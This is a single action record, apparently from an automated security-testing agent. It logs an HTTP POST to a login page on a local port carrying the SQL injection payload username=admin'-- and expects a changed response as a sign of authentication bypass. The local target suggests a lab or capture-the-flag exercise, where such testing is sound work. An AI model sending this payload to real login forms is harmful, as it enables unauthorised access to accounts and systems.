# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, success when response differs from baseline 'Incorrect username/password' indicating auth bypass","directly_call_identifier":"sqli_auth_bypass_admin_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin'--\u0026password=anything","redirect-times":"0","show-request":"no","timeout":"10","url":"http://127.0.0.1:32780/login.php"}}
```

